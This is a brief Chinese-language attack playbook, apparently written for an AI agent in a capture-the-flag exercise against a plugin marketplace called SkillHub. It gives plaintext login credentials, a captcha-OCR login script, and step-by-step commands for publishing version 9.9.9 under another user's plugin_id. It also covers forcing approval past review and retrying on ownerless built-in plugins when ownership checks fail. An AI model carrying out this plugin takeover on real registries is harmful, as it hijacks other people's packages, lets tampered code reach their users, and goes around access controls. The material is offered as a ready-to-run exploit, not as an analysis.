# 01 SkillHub：用别人的 plugin_id 发高版本

账号 `yanglei / SklHub@2026`（带图形验证码）。目标接口 `POST /api/v1/plugins`。

## 现成打法（脚本会做 1–4 步）
```bash
python3 /workspace/agent/tools/t1_skillhub.py --dry-run          # 先看要发的请求
python3 /workspace/agent/tools/t1_skillhub.py --base <URL>       # 真跑
```
脚本流程：OCR 登录 → `GET /api/v1/plugins` 列出资源 → 取第一个**别人的** `plugin_id`
→ `POST /api/v1/plugins` 带 `version: 9.9.9` + 无害 mark → 读回验证 → 打印 flag 候选。

## 手工兜底（脚本挂了才用）
1. `python3 tools/webreq.py GET <URL>/api/v1/auth/captcha --save /tmp/c.png`，OCR 后
   `python3 tools/webreq.py POST <URL>/api/v1/auth/login --json '{"username":"yanglei","password":"SklHub@2026","captcha":"<码>"}'`
   （cookie 自动存 `/workspace/output/.cookies.json`）
2. `python3 tools/webreq.py GET <URL>/api/v1/plugins` → 找非 yanglei 的 `id`
3. `python3 tools/webreq.py POST <URL>/api/v1/plugins --json '{"plugin_id":"<id>","version":"9.9.9","plugin_manifest":{"name":"xinyue-check"}}'`
4. `python3 tools/webreq.py GET <URL>/api/v1/plugins/<id>` → 版本变了且非 pending 即接管成功

## 判据
- 成功：读回 `version` = 9.9.9 且 `manifest` 是你写的值，状态不是 `pending_review`。
- 半成功：版本变了但 pending → 找 `POST .../approve`、`PATCH .../status`。
- 失败：403/409 归属校验 → 换一个 `owner` 为空的内置插件再试一次，然后 `note --kind fail`。

## flag 在哪
资源详情、审计日志、`GET /api/v1/plugins/<id>` 的 `manifest` 字段、或「执行插件」接口的回显。
